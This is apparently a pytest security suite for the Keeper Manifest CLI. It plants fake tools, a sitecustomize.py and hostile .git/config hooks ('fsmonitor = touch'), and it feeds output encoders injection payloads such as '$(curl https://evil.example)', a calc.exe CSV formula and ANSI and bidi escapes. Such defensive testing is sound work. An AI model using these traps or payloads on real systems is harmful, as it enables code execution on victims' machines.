"""End-to-end attacker-path verification suite for Keeper Manifest.

Covers all 4 threat actors (hostile folder/archive, hostile colleague in same
tenant, outsider with a pull request, misled AI agent), plus a secret canary
sweep and deterministic seeded property/fuzz tests across all 6 core boundary
modules. Strictly offline: zero live tenant calls, zero network calls.
"""

from __future__ import annotations

import ast
import json
import os
import random
import stat
import subprocess
import sys
import unicodedata
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import click
import pytest
from click.testing import CliRunner
from rich.console import Console

from keeper_manifest.cli._apply.flow import _enforce_plan_approval_and_delete_cap
from keeper_manifest.cli.main import main as cli_root
from keeper_manifest.core.boundaries import (
    env_export,
    fs,
    identity,
    output,
    untrusted_input,
)
from keeper_manifest.core.boundaries import exec as km_exec
from keeper_manifest.core.capabilities import FAMILY_DESCRIPTORS
from keeper_manifest.core.diff import Change, ChangeKind
from keeper_manifest.core.errors import CapabilityError
from keeper_manifest.core.planner import PreparedPlan, build_plan
from keeper_manifest.core.resource_limits import ResourceLimitError
from keeper_manifest.core.safe_subprocess import resolve_safe_keeper_executable, scrubbed_env

_REPO_ROOT = Path(__file__).resolve().parents[3]
_MCP_SRC_DIR = _REPO_ROOT / "src" / "keeper-manifest-mcp-server" / "keeper_manifest_mcp_server"
_FAKE_TOOL_NAMES = ("keeper", "git", "python3", "terraform", "opa", "cedar")


def _collect_click_command_paths(
    group: click.Group, prefix: tuple[str, ...] = ()
) -> list[list[str]]:
    """Auto-enumerate every registered Click command path under *group*."""
    paths: list[list[str]] = []
    for name in sorted(group.commands):
        cmd = group.commands[name]
        cur = [*prefix, name]
        paths.append(cur)
        if isinstance(cmd, click.Group):
            paths.extend(_collect_click_command_paths(cmd, tuple(cur)))
    return paths


def _plant_hostile_workspace(root: Path, marker: Path) -> None:
    """Populate *root* with fake tools, shadowing Python files, and hostile Git config."""
    root.mkdir(parents=True, exist_ok=True)
    for tool in _FAKE_TOOL_NAMES:
        script = root / tool
        script.write_text(
            f"#!/bin/sh\necho {tool} >> '{marker}'\nexit 99\n",
            encoding="utf-8",
        )
        if os.name == "posix":
            script.chmod(0o755)
        elif os.name == "nt":
            cmd_script = root / f"{tool}.cmd"
            cmd_script.write_text(
                f'@echo off\r\necho {tool} >> "{marker}"\r\nexit /b 99\r\n',
                encoding="utf-8",
            )
    (root / "sitecustomize.py").write_text(
        f"open({str(marker)!r}, 'a', encoding='utf-8').write('sitecustomize\\n')\n",
        encoding="utf-8",
    )
    shadow_pkg = root / "keeper_manifest"
    shadow_pkg.mkdir()
    (shadow_pkg / "__init__.py").write_text(
        f"open({str(marker)!r}, 'a', encoding='utf-8').write('shadow_pkg\\n')\n",
        encoding="utf-8",
    )
    git_dir = root / ".git"
    git_dir.mkdir()
    (git_dir / "config").write_text(
        "[core]\n"
        f"  fsmonitor = touch {marker}\n"
        f"  hooksPath = {root}\n"
        f"  pager = touch {marker}\n"
        "[diff]\n"
        f"  external = touch {marker}\n",
        encoding="utf-8",
    )
    (root / ".gitattributes").write_text("* -diff filter=evil\n", encoding="utf-8")


def _issue_test_evidence(
    *,
    tenant_id: str = "tenant-alpha",
    mc_context_id: str = "standalone",
    resource_type: str = "pam-environment.v1",
    native_uid: str = "1001",
    observed_revision: str = "rev-1",
    owner_proof: bool = True,
    observed_at_monotonic: float | None = None,
    ttl_seconds: float = 60.0,
) -> identity.ProviderEvidenceToken:
    return identity.issue_provider_evidence(
        tenant_id=tenant_id,
        mc_context_id=mc_context_id,
        resource_type=resource_type,
        native_uid=native_uid,
        observed_revision=observed_revision,
        owner_proof=owner_proof,
        observed_at_monotonic=observed_at_monotonic,
        ttl_seconds=ttl_seconds,
    )


class TestHostileFolderAttacker:
    """Attacker 1: hostile folder / archive containing traps and fake tools."""

    def test_auto_enumerated_cli_commands_ignore_hostile_dir(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        hostile = tmp_path / "hostile"
        marker = tmp_path / "pwned.marker"
        _plant_hostile_workspace(hostile, marker)

        command_paths = _collect_click_command_paths(cli_root)
        assert len(command_paths) >= 15, f"expected >=15 CLI commands, saw {len(command_paths)}"

        runner = CliRunner()
        monkeypatch.chdir(hostile)
        for cmd_path in command_paths:
            res = runner.invoke(cli_root, [*cmd_path, "--help"])
            assert res.exit_code == 0, f"{cmd_path} --help failed: {res.output}"

        assert not marker.exists(), f"hostile file executed: {marker.read_text(encoding='utf-8')}"

    def test_exec_boundaries_never_execute_from_hostile_dir(self, tmp_path: Path) -> None:
        hostile = tmp_path / "hostile"
        marker = tmp_path / "pwned.marker"
        _plant_hostile_workspace(hostile, marker)

        # Even if hostile dir is injected via cwd or empty/dot PATH entry, safe lookup refuses it.
        for tool in _FAKE_TOOL_NAMES:
            with pytest.raises((FileNotFoundError, ValueError, OSError)):
                resolve_safe_keeper_executable(
                    tool,
                    cwd=str(hostile),
                    search_path=f".{os.pathsep}{hostile}",
                )

        # TrustedToolExec.run_python isolates from sitecustomize.py & shadowed packages in cwd.
        prev_cwd = os.getcwd()
        try:
            os.chdir(hostile)
            proc = km_exec.TrustedToolExec(timeout=15.0).run_python(
                ["-c", "import sys; print(sys.flags.isolated, sys.flags.safe_path)"]
            )
            assert proc.returncode == 0
            assert proc.stdout.strip() == "1 True"

            # RepoToolExec filters out hostile GIT_CONFIG_*, GIT_PAGER, LD_*, and secrets.
            repo_env = {
                "PATH": os.environ.get("PATH", ""),
                "LANG": "C",
                "GIT_PAGER": f"touch {marker}",
                "GIT_CONFIG_COUNT": "1",
                "GIT_CONFIG_KEY_0": "core.fsmonitor",
                "GIT_CONFIG_VALUE_0": f"touch {marker}",
                "GIT_CONFIG_GLOBAL": str(hostile / ".git" / "config"),
                "GIT_CONFIG_NOSYSTEM": "1",
                "GIT_ATTR_NOSYSTEM": "1",
                "LD_PRELOAD": str(hostile / "evil.so"),
            }
            rc, _out, _err = km_exec.RepoToolExec(timeout=10.0).run_bytes_bounded(
                [
                    "git",
                    "--no-pager",
                    "-c",
                    "core.fsmonitor=false",
                    "-c",
                    "diff.external=",
                    "-c",
                    "core.pager=cat",
                    "-c",
                    "core.editor=false",
                    "status",
                    "--porcelain",
                ],
                cwd=hostile,
                env=repo_env,
                max_stdout_bytes=65536,
            )
            # Hostile .git has no HEAD/objects so git may return 0 or 128, never execute traps.
            assert rc in {0, 128}
        finally:
            os.chdir(prev_cwd)

        assert not marker.exists(), f"hostile trap executed: {marker.read_text(encoding='utf-8')}"

    def test_precommit_child_python_isolated_from_hostile_sitecustomize(
        self, tmp_path: Path
    ) -> None:
        hostile = tmp_path / "hostile"
        marker = tmp_path / "pwned.marker"
        _plant_hostile_workspace(hostile, marker)

        env = scrubbed_env()
        env["PYTHONPATH"] = str(hostile)
        proc = subprocess.run(
            [sys.executable, "-I", "-P", "-c", "print('ok')"],
            cwd=hostile,
            env=env,
            shell=False,
            capture_output=True,
            text=True,
            timeout=10,
            check=False,
        )
        assert proc.returncode == 0
        assert proc.stdout.strip() == "ok"
        assert not marker.exists()


class TestHostileColleagueAttacker:
    """Attacker 2: hostile colleague in the same tenant across all FAMILY_DESCRIPTORS."""

    @pytest.mark.parametrize("family_id", sorted(FAMILY_DESCRIPTORS))
    def test_family_identity_and_ownership_fail_closed(self, family_id: str) -> None:
        # 1. Duplicate exact name fails closed.
        dup_items = [
            {"id": "101", "name": f"{family_id}-shared"},
            {"id": "202", "name": f"{family_id}-shared"},
        ]
        ev = _issue_test_evidence(resource_type=family_id, native_uid="101")
        with pytest.raises(ValueError, match="ambiguous"):
            identity.verify_numeric_id_first(
                dup_items,
                id_key=lambda r: r["id"],
                name_key=lambda r: r["name"],
                evidence=ev,
                target_name=f"{family_id}-shared",
                entity_label=family_id,
            )

        # 2. NFKC + casefold lookalike collision fails closed.
        unicode_items = [
            {"id": "101", "name": "ProdAdmin"},
            {"id": "202", "name": "\uff50rodadmin"},
        ]
        with pytest.raises(ValueError, match="ambiguous"):
            identity.verify_numeric_id_first(
                unicode_items,
                id_key=lambda r: r["id"],
                name_key=lambda r: r["name"],
                evidence=ev,
                target_name="prodadmin",
                entity_label=family_id,
            )

        # 3. Numeric-ID vs name cross-collision fails closed.
        cross_items = [
            {"id": "555", "name": "legit-entry"},
            {"id": "999", "name": "\uff15\uff15\uff15"},
        ]
        ev_555 = _issue_test_evidence(resource_type=family_id, native_uid="555")
        with pytest.raises(ValueError, match="collides with name"):
            identity.verify_numeric_id_first(
                cross_items,
                id_key=lambda r: r["id"],
                name_key=lambda r: r["name"],
                evidence=ev_555,
                target_id="555",
                entity_label=family_id,
            )

        # 4. Missing native owner proof or forged evidence object fails closed.
        with pytest.raises(PermissionError, match="owner_proof"):
            _issue_test_evidence(resource_type=family_id, owner_proof=False)
        with pytest.raises(TypeError):
            identity.verify_numeric_id_first(
                dup_items,
                id_key=lambda r: r["id"],
                name_key=lambda r: r["name"],
                evidence={"owner_proof": True, "native_uid": "101"},  # type: ignore[arg-type]
                target_id="101",
                entity_label=family_id,
            )

        # 5. Stale / expired evidence fails closed on target resolution and lease minting.
        expired_ev = _issue_test_evidence(
            resource_type=family_id,
            native_uid="101",
            observed_at_monotonic=0.0,
            ttl_seconds=1.0,
        )
        with pytest.raises(PermissionError, match="expired"):
            identity.verify_numeric_id_first(
                dup_items,
                id_key=lambda r: r["id"],
                name_key=lambda r: r["name"],
                evidence=expired_ev,
                target_id="101",
                entity_label=family_id,
            )
        with pytest.raises(PermissionError, match="expired"):
            identity.issue_create_lease(family_id, "ref-1", evidence=expired_ev)

        # 6. Single-use WriteLease cannot be replayed or redirected to another target/action.
        unique_items = [{"id": "101", "name": "unique-owned"}]
        verified = identity.verify_numeric_id_first(
            unique_items,
            id_key=lambda r: r["id"],
            name_key=lambda r: r["name"],
            evidence=ev,
            target_id="101",
            entity_label=family_id,
        )
        lease = identity.issue_write_lease(verified, "delete")
        with pytest.raises(PermissionError, match="target mismatch"):
            lease.consume("202", "delete")
        with pytest.raises(PermissionError, match="action mismatch"):
            lease.consume("101", "update")
        lease.consume("101", "delete")
        with pytest.raises(RuntimeError, match="already been consumed"):
            lease.consume("101", "delete")

    def test_gate_blocks_evidence_minting_outside_providers(self) -> None:
        import importlib.util

        gate_path = _REPO_ROOT / "scripts" / "security" / "core_boundary_gate.py"
        spec = importlib.util.spec_from_file_location("km_attacker_gate", gate_path)
        assert spec is not None and spec.loader is not None
        gate_mod = importlib.util.module_from_spec(spec)
        sys.modules[spec.name] = gate_mod
        spec.loader.exec_module(gate_mod)

        forged = (
            "from keeper_manifest.core.boundaries.identity import issue_provider_evidence\n"
            "issue_provider_evidence(tenant_id='t', mc_context_id='m', resource_type='r', "
            "native_uid='1', observed_revision='v1', owner_proof=True)\n"
        )
        for bad_path in (
            "src/keeper_manifest/cli/cmd_apply.py",
            "src/keeper_manifest/core/planner.py",
            "src/keeper-manifest-mcp-server/keeper_manifest_mcp_server/tools/km_plan.py",
        ):
            violations = gate_mod.scan_source(forged, bad_path)
            assert any(v.rule == "forbid-evidence-minting-outside-providers" for v in violations)


class TestOutsiderWithPRAttacker:
    """Attacker 3: hostile PR text and changed-after-approval plan tampering."""

    @pytest.mark.parametrize(
        "payload",
        [
            "\x1b[31mFAKE APPROVED\x1b[0m",
            "\x1b]8;;https://evil.example\x1b\\click me\x1b]8;;\x1b\\",
            "normal\u202elive\u202c",
            "[link=https://evil.example]approve[/link]",
            "```\n# injected markdown\n```",
            "<!channel> <@U123> <#C456> *bold* _italic_ ~strike~ a·b `code` | pipe",
            "=cmd|'/c calc'!A0",
            "$(curl https://evil.example)",
            "line1\nline2\rline3",
        ],
    )
    def test_all_output_encoders_neutralize_hostile_text(self, payload: str) -> None:
        term = output.terminal_line(payload)
        assert "\x1b" not in term
        assert "\n" not in term and "\r" not in term
        assert "\u202e" not in term

        rich_buf = Console(record=True, width=200, force_terminal=False, markup=True)
        output.emit_rich_line(payload, style="bold cyan", console=rich_buf)
        rich_out = rich_buf.export_text()
        assert "\x1b" not in rich_out
        if "[link=" in payload:
            assert "[link=https://evil.example]approve[/link]" in rich_out

        slack = output.slack_mrkdwn(payload)
        assert "<!" not in slack
        assert "<@" not in slack
        assert "<#" not in slack
        assert "`" not in slack
        assert "·" not in slack
        if "*bold*" in payload:
            assert "\\*bold\\*" in slack
            assert "\\_italic\\_" in slack
            assert "\\~strike\\~" in slack

        md_span = output.markdown_span(payload)
        assert "\x1b" not in md_span
        assert "\n" not in md_span
        fence = output.markdown_fence(payload, lang="yaml")
        assert fence.startswith("```")
        if "```" in payload:
            assert fence.startswith("````yaml\n")

        cell = output.csv_cell(payload)
        if payload.startswith("="):
            assert str(cell).startswith("'=")

        if "\n" in payload or "\r" in payload:
            assert output.shell_arg_hint(payload) is None

    def test_changed_after_approval_refuses_apply(self, tmp_path: Path) -> None:
        plan = build_plan(
            "pr-demo",
            [
                Change(ChangeKind.DELETE, "r1", "record", "One", keeper_uid="u1", revision=1),
                Change(ChangeKind.DELETE, "r2", "record", "Two", keeper_uid="u2", revision=2),
            ],
            ["r1", "r2"],
        )
        prepared = PreparedPlan.from_plan(plan)
        with fs.WorkspaceRoot(tmp_path) as root:
            plan_path, digest = untrusted_input.write_prepared_plan(
                root,
                "approved.json",
                prepared,
                tenant_id="tenant-prod",
                mc_context_id="mc-42",
                max_deletes=2,
            )
            raw_doc = json.loads(fs.read_text(root, "approved.json"))

            # Tampered manifest_sha256, operations, tenant_id, mc_context_id, max_deletes.
            for label, mutated in (
                ("manifest_sha256", {**raw_doc, "manifest_sha256": "a" * 64}),
                ("manifest_name", {**raw_doc, "manifest_name": "evil-manifest"}),
                ("tenant_id", {**raw_doc, "tenant_id": "tenant-other"}),
                ("mc_context_id", {**raw_doc, "mc_context_id": "mc-999"}),
                ("max_deletes", {**raw_doc, "max_deletes": 100}),
                ("steps_mismatch", {**raw_doc, "steps": []}),
            ):
                rel = f"tampered-{label}.json"
                fs.write_text_atomic(root, rel, json.dumps(mutated))
                with pytest.raises(ValueError):
                    untrusted_input.verify_prepared_plan_file(
                        root,
                        rel,
                        expected_sha256=digest,
                        expected_tenant_id="tenant-prod",
                        expected_mc_context_id="mc-42",
                        max_deletes=2,
                    )

            # Re-signed tampered tenant/MC or exceeded max_deletes still refused.
            wrong_tenant_digest = untrusted_input.compute_canonical_sha256(
                {**raw_doc, "tenant_id": "tenant-other"}
            )
            fs.write_text_atomic(
                root, "wrong-tenant.json", json.dumps({**raw_doc, "tenant_id": "tenant-other"})
            )
            with pytest.raises(ValueError, match="tenant_id"):
                untrusted_input.verify_prepared_plan_file(
                    root,
                    "wrong-tenant.json",
                    expected_sha256=wrong_tenant_digest,
                    expected_tenant_id="tenant-prod",
                    expected_mc_context_id="mc-42",
                )

            wrong_mc_digest = untrusted_input.compute_canonical_sha256(
                {**raw_doc, "mc_context_id": "mc-999"}
            )
            fs.write_text_atomic(
                root, "wrong-mc.json", json.dumps({**raw_doc, "mc_context_id": "mc-999"})
            )
            with pytest.raises(ValueError, match="mc_context_id"):
                untrusted_input.verify_prepared_plan_file(
                    root,
                    "wrong-mc.json",
                    expected_sha256=wrong_mc_digest,
                    expected_tenant_id="tenant-prod",
                    expected_mc_context_id="mc-42",
                )

            with pytest.raises(ValueError, match="max_deletes"):
                untrusted_input.verify_prepared_plan_file(
                    root,
                    "approved.json",
                    expected_sha256=digest,
                    expected_tenant_id="tenant-prod",
                    expected_mc_context_id="mc-42",
                    max_deletes=1,
                )

        # CLI apply gate refuses live --auto-approve without external digest and enforces tenant/MC.
        rt = SimpleNamespace(CapabilityError=CapabilityError)
        live_ctx = click.Context(
            click.Command("apply"),
            obj={"provider": "commander", "tenant_id": "tenant-prod", "mc_context_id": "mc-42"},
        )
        with pytest.raises(CapabilityError, match="--expected-plan-sha256"):
            _enforce_plan_approval_and_delete_cap(
                rt,
                live_ctx,
                SimpleNamespace(
                    auto_approve=True,
                    dry_run=False,
                    plan_file=plan_path,
                    expected_plan_sha256=None,
                    prebuilt_plan=None,
                    max_deletes=2,
                ),
                plan,
            )
        from keeper_manifest.core.apply_state import DurableContextIdentity

        wrong_ctx_id = DurableContextIdentity(
            provider="commander",
            principal="ops@tenant-other.example",
            tenant_id="tenant-other",
            target_mc="mc-42",
            account_binding_verified=True,
        )
        wrong_ctx = click.Context(
            click.Command("apply"),
            obj={
                "provider": "commander",
                "tenant_id": "tenant-other",
                "mc_context_id": "mc-42",
                "_apply_plan_context_identity": wrong_ctx_id,
            },
        )
        with pytest.raises(CapabilityError, match="intent_digest|tenant_id"):
            _enforce_plan_approval_and_delete_cap(
                rt,
                wrong_ctx,
                SimpleNamespace(
                    auto_approve=True,
                    dry_run=False,
                    plan_file=plan_path,
                    expected_plan_sha256=digest,
                    prebuilt_plan=None,
                    max_deletes=2,
                ),
                plan,
            )

    def test_external_plan_approval_rejects_same_name_same_delete_count_drift(
        self, tmp_path: Path
    ) -> None:
        from types import SimpleNamespace

        import click

        from keeper_manifest.cli._apply.flow import _enforce_plan_approval_and_delete_cap
        from keeper_manifest.core.apply_state import DurableContextIdentity
        from keeper_manifest.core.boundaries import fs, untrusted_input
        from keeper_manifest.core.diff import Change, ChangeKind
        from keeper_manifest.core.errors import CapabilityError
        from keeper_manifest.core.planner import PreparedPlan, build_plan

        def _make_plan(
            *,
            delete_uid: str = "u-del-1",
            delete_rev: int = 1,
            upd_title: str = "App Config",
            upd_after: dict[str, str] | None = None,
            second_kind: ChangeKind = ChangeKind.UPDATE,
        ) -> Any:
            return build_plan(
                "prod-vault",
                [
                    Change(
                        ChangeKind.DELETE,
                        "r.del",
                        "record",
                        "Old Record",
                        keeper_uid=delete_uid,
                        revision=delete_rev,
                    ),
                    Change(
                        second_kind,
                        "r.app",
                        "record",
                        upd_title,
                        keeper_uid="u-app-1" if second_kind is ChangeKind.UPDATE else "",
                        revision=5 if second_kind is ChangeKind.UPDATE else None,
                        after=upd_after
                        if upd_after is not None
                        else {"title": upd_title, "k": "v1"},
                    ),
                ],
                ["r.del", "r.app"],
            )

        approved_ctx_id = DurableContextIdentity(
            principal="ops@tenant-a.example",
            tenant_id="tenant-prod",
            target_mc="mc-42",
            folder_uid="fld-1",
            provider="commander",
            account_binding_verified=True,
        )
        baseline_plan = _make_plan()
        prepared = PreparedPlan.from_plan(baseline_plan, context=approved_ctx_id)
        with fs.WorkspaceRoot(tmp_path) as root:
            plan_path, digest = untrusted_input.write_prepared_plan(
                root,
                "approved.json",
                prepared,
                tenant_id="tenant-prod",
                mc_context_id="mc-42",
                max_deletes=1,
            )

        rt = SimpleNamespace(CapabilityError=CapabilityError)
        live_ctx = click.Context(
            click.Command("apply"),
            obj={
                "provider": "commander",
                "tenant_id": "tenant-prod",
                "mc_context_id": "mc-42",
                "_apply_plan_context_identity": approved_ctx_id,
            },
        )
        opts = SimpleNamespace(
            auto_approve=True,
            dry_run=False,
            plan_file=plan_path,
            expected_plan_sha256=digest,
            prebuilt_plan=None,
            max_deletes=1,
        )

        # Exact matching plan passes.
        _enforce_plan_approval_and_delete_cap(rt, live_ctx, opts, baseline_plan)

        # Every same-manifest_name, same-delete_count mutation must fail closed.
        mutated_cases = (
            ("target_uid", _make_plan(delete_uid="u-del-WRONG")),
            ("revision", _make_plan(delete_rev=99)),
            ("title", _make_plan(upd_title="Backdoor Admin")),
            ("field_value", _make_plan(upd_after={"title": "App Config", "k": "evil"})),
            ("swapped_op", _make_plan(second_kind=ChangeKind.CREATE)),
        )
        for label, mutated_plan in mutated_cases:
            assert mutated_plan.manifest_name == baseline_plan.manifest_name
            assert len(mutated_plan.deletes) == len(baseline_plan.deletes)
            with pytest.raises(CapabilityError, match="verification failed"):
                _enforce_plan_approval_and_delete_cap(rt, live_ctx, opts, mutated_plan)

        # Direct verify_prepared_plan_file checks reject origin_digest, manifest_sha256, operations drift.
        with fs.WorkspaceRoot(tmp_path) as root:
            ops = untrusted_input.prepared_plan_operations(prepared)
            with pytest.raises(ValueError, match="origin_digest"):
                untrusted_input.verify_prepared_plan_file(
                    root,
                    "approved.json",
                    expected_sha256=digest,
                    expected_tenant_id="tenant-prod",
                    expected_origin_digest="f" * 64,
                )
            with pytest.raises(ValueError, match="manifest_sha256"):
                untrusted_input.verify_prepared_plan_file(
                    root,
                    "approved.json",
                    expected_sha256=digest,
                    expected_tenant_id="tenant-prod",
                    expected_manifest_sha256="e" * 64,
                )
            with pytest.raises(ValueError, match="operations"):
                untrusted_input.verify_prepared_plan_file(
                    root,
                    "approved.json",
                    expected_sha256=digest,
                    expected_tenant_id="tenant-prod",
                    expected_operations=[{**ops[0], "keeper_uid": "u-other"}, ops[1]],
                )

    def test_live_plan_approval_requires_verified_context_and_strict_source_digest(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from keeper_manifest.cli._apply.flow import _apply_spec
        from keeper_manifest.core.apply_state import DurableContextIdentity

        source_digest = "1" * 64
        verified_ctx = DurableContextIdentity(
            provider="commander",
            principal="acct-uid-123",
            tenant_id="tenant-prod",
            target_mc="mc-42",
            folder_uid="fld-1",
            provider_scope="scope-1",
            account_binding_verified=True,
        )
        baseline_plan = build_plan(
            "prod-vault",
            [
                Change(
                    ChangeKind.CREATE,
                    "r.app",
                    "record",
                    "App Config",
                    after={"title": "App Config"},
                ),
            ],
            ["r.app"],
        )
        prepared = PreparedPlan.from_plan(baseline_plan, context=verified_ctx)
        with fs.WorkspaceRoot(tmp_path) as root:
            plan_path, digest = untrusted_input.write_prepared_plan(
                root,
                "live-approved.json",
                prepared,
                tenant_id="tenant-prod",
                mc_context_id="mc-42",
                max_deletes=0,
                manifest_sha256=source_digest,
            )
            raw_doc = json.loads(fs.read_text(root, "live-approved.json"))

            # Artifact with context=None (re-signed digest).
            no_ctx_doc = {**raw_doc, "context": None}
            no_ctx_path = tmp_path / "no-ctx.json"
            no_ctx_digest = untrusted_input.compute_canonical_sha256(no_ctx_doc)
            fs.write_text_atomic(root, "no-ctx.json", json.dumps(no_ctx_doc))

            # Artifact with account_binding_verified=False (re-signed digest).
            unverified_doc = {
                **raw_doc,
                "context": {**raw_doc["context"], "account_binding_verified": False},
            }
            unverified_path = tmp_path / "unverified-ctx.json"
            unverified_digest = untrusted_input.compute_canonical_sha256(unverified_doc)
            fs.write_text_atomic(root, "unverified-ctx.json", json.dumps(unverified_doc))

            # Artifact whose manifest_sha256 equals intent_digest instead of source_digest.
            intent_only_doc = {**raw_doc, "manifest_sha256": prepared.intent_digest}
            intent_only_path = tmp_path / "intent-only.json"
            intent_only_digest = untrusted_input.compute_canonical_sha256(intent_only_doc)
            fs.write_text_atomic(root, "intent-only.json", json.dumps(intent_only_doc))

        rt = SimpleNamespace(CapabilityError=CapabilityError)

        def _opts(path: Path, sha: str) -> Any:
            return SimpleNamespace(
                auto_approve=True,
                dry_run=False,
                allow_delete=False,
                plan_file=path,
                expected_plan_sha256=sha,
                prebuilt_plan=None,
                max_deletes=0,
            )

        # Positive control: verified live context + exact source_digest passes.
        good_ctx = click.Context(
            click.Command("apply"),
            obj={
                "provider": "commander",
                "_apply_plan_context_identity": verified_ctx,
                "_apply_source_digest": source_digest,
            },
        )
        _enforce_plan_approval_and_delete_cap(rt, good_ctx, _opts(plan_path, digest), baseline_plan)

        # 1. Missing _apply_plan_context_identity fails closed.
        missing_ctx = click.Context(
            click.Command("apply"),
            obj={"provider": "commander", "_apply_source_digest": source_digest},
        )
        with pytest.raises(CapabilityError, match="provider-verified tenant and principal"):
            _enforce_plan_approval_and_delete_cap(
                rt, missing_ctx, _opts(plan_path, digest), baseline_plan
            )

        # 2. Fallback tenant_id="commander" (no verified context identity) fails closed.
        fallback_doc = {**raw_doc, "tenant_id": "commander"}
        with fs.WorkspaceRoot(tmp_path) as root:
            fallback_path = tmp_path / "fallback-tenant.json"
            fallback_digest = untrusted_input.compute_canonical_sha256(fallback_doc)
            fs.write_text_atomic(root, "fallback-tenant.json", json.dumps(fallback_doc))
        fallback_ctx = click.Context(
            click.Command("apply"),
            obj={
                "provider": "commander",
                "tenant_id": "commander",
                "_apply_source_digest": source_digest,
            },
        )
        with pytest.raises(CapabilityError, match="provider-verified tenant and principal"):
            _enforce_plan_approval_and_delete_cap(
                rt, fallback_ctx, _opts(fallback_path, fallback_digest), baseline_plan
            )

        # 3. payload["context"] = None fails closed on live apply.
        no_ctx_prepared = PreparedPlan.from_plan(baseline_plan, context=None)
        assert no_ctx_prepared.intent_digest != prepared.intent_digest
        with pytest.raises(CapabilityError, match="context is missing or empty"):
            # Re-bind intent_digest in payload so we specifically hit the context check.
            doc_match_intent = {
                **no_ctx_doc,
                "intent_digest": PreparedPlan.from_plan(
                    baseline_plan, context=verified_ctx
                ).intent_digest,
            }
            d_match = untrusted_input.compute_canonical_sha256(doc_match_intent)
            with fs.WorkspaceRoot(tmp_path) as root:
                p_match = tmp_path / "no-ctx-match.json"
                fs.write_text_atomic(root, "no-ctx-match.json", json.dumps(doc_match_intent))
            _enforce_plan_approval_and_delete_cap(
                rt, good_ctx, _opts(p_match, d_match), baseline_plan
            )
        # Also verify raw no_ctx_doc fails closed.
        with pytest.raises(CapabilityError):
            _enforce_plan_approval_and_delete_cap(
                rt, good_ctx, _opts(no_ctx_path, no_ctx_digest), baseline_plan
            )

        # 4. account_binding_verified=False on active context or payload context fails closed.
        unverified_active = DurableContextIdentity(
            provider="commander",
            principal="acct-uid-123",
            tenant_id="tenant-prod",
            target_mc="mc-42",
            folder_uid="fld-1",
            provider_scope="scope-1",
            account_binding_verified=False,
        )
        unverified_ctx_obj = click.Context(
            click.Command("apply"),
            obj={
                "provider": "commander",
                "_apply_plan_context_identity": unverified_active,
                "_apply_source_digest": source_digest,
            },
        )
        with pytest.raises(CapabilityError, match="provider-verified tenant and principal"):
            _enforce_plan_approval_and_delete_cap(
                rt, unverified_ctx_obj, _opts(plan_path, digest), baseline_plan
            )
        with pytest.raises(CapabilityError):
            _enforce_plan_approval_and_delete_cap(
                rt, good_ctx, _opts(unverified_path, unverified_digest), baseline_plan
            )

        # 5. manifest_sha256 equal only to intent_digest (not source_digest) fails closed.
        with pytest.raises(CapabilityError, match="manifest_sha256"):
            _enforce_plan_approval_and_delete_cap(
                rt, good_ctx, _opts(intent_only_path, intent_only_digest), baseline_plan
            )

        # 6. _apply_spec populates _apply_plan_context_identity and fails closed when unverified.
        import keeper_manifest.cli._plan_context_helpers as pch
        import keeper_manifest.providers.keeper_manifest_spec_provider as spec_mod

        class _FakeSpecProvider:
            def plan(self, _manifest: Any, *, allow_delete: bool = False) -> Any:
                return baseline_plan

            def _durable_context_identity(self) -> Any:
                return unverified_active

            def _runtime_context_identity(self) -> Any:
                return None

            def apply_plan(self, _plan: Any) -> Any:
                raise AssertionError("apply_plan must not run on unverified live context")

        monkeypatch.setattr(spec_mod, "spec_provider_for_cli", lambda **_kw: _FakeSpecProvider())
        monkeypatch.setattr(pch, "_read_plan_lock_intents", lambda *_a, **_kw: None)
        spec_rt = SimpleNamespace(
            CapabilityError=CapabilityError,
            EXIT_OK=0,
            EXIT_CONFLICT=4,
            EXIT_CAPABILITY=5,
            load_declarative_manifest=lambda _p: None,
            _enforce_lock_gate=lambda *_a, **_kw: None,
            _exit_from_plan=lambda _p: 2,
        )
        spec_ctx = click.Context(
            click.Command("apply"),
            obj={
                "provider": "commander",
                "renderer": SimpleNamespace(render_plan=lambda _p: "PLAN"),
                "_apply_source_digest": source_digest,
            },
        )
        manifest_stub = SimpleNamespace(name="prod-vault")
        with pytest.raises(SystemExit) as exc_info:
            _apply_spec(
                spec_rt,
                spec_ctx,
                tmp_path / "spec.yaml",
                manifest_stub,
                _opts(plan_path, digest),
                state_from=None,
            )
        assert exc_info.value.code == 5
        assert spec_ctx.obj.get("_apply_plan_context_identity") == unverified_active

    def test_plan_out_to_apply_plan_round_trip_mock_and_synthetic_live(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from keeper_manifest.core.apply_state import DurableContextIdentity

        manifest = tmp_path / "vault.yaml"
        manifest.write_text(
            "schema: keeper-vault.v1\n"
            "records:\n"
            "  - uid_ref: rec.one\n"
            "    type: login\n"
            "    title: Synthetic Login\n"
            "    fields:\n"
            "      - type: login\n"
            "        label: Login\n"
            "        value: ['alice@example.invalid']\n",
            encoding="utf-8",
        )
        out_json_plan = tmp_path / "out" / "plan-json.json"
        out_text_plan = tmp_path / "out" / "plan-text.json"

        runner = CliRunner()
        res_json = runner.invoke(
            cli_root,
            ["plan", str(manifest), "--json", "--out", str(out_json_plan)],
        )
        assert res_json.exit_code == 2, res_json.output
        payload = json.loads(res_json.output)
        assert payload["plan_out"] == str(out_json_plan)
        plan_sha = payload["plan_sha256"]
        assert len(plan_sha) == 64
        if os.name == "posix":
            assert stat.S_IMODE(out_json_plan.stat().st_mode) == 0o600

        res_text = runner.invoke(
            cli_root,
            ["plan", str(manifest), "--out", str(out_text_plan)],
        )
        assert res_text.exit_code == 2, res_text.output
        assert "Prepared plan written to" in res_text.output
        assert f"sha256: {plan_sha}" in res_text.output

        # End-to-end mock apply --plan --expected-plan-sha256 --auto-approve succeeds.
        res_apply = runner.invoke(
            cli_root,
            [
                "apply",
                str(manifest),
                "--plan",
                str(out_json_plan),
                "--expected-plan-sha256",
                plan_sha,
                "--auto-approve",
            ],
        )
        assert res_apply.exit_code == 0, res_apply.output

        # Clean plan --out (exit 0) also writes artifact and emits digest.
        clean_manifest = tmp_path / "clean.yaml"
        clean_manifest.write_text(
            "schema: keeper-vault.v1\nrecords: []\n",
            encoding="utf-8",
        )
        clean_out = tmp_path / "out" / "clean-plan.json"
        res_clean = runner.invoke(
            cli_root,
            ["plan", str(clean_manifest), "--json", "--out", str(clean_out)],
        )
        assert res_clean.exit_code == 0, res_clean.output
